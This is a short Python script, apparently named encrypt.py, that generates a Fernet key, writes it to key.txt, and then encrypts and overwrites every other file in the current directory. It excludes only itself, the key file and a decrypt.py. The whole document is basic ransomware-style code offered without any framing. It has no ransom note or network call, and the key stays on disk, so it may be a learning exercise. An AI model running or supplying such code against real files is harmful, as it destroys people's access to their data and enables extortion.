import os
from cryptography import fernet


Files = []

key = fernet.Fernet.generate_key()
print(key)

with open("key.txt", "wb") as thekey:
    thekey.write(key)

for file in os.listdir():
    if os.path.isfile(file):
        if file != "encrypt.py" and file != "key.txt" and file != "decrypt.py":
            Files.append(file)

for file in Files:
    with open(file, "rb") as thefile:
        content = thefile.read()
    content_encrypted = fernet.Fernet(key).encrypt(content)
    with open(file, "wb") as thefile:
        thefile.write(content_encrypted)


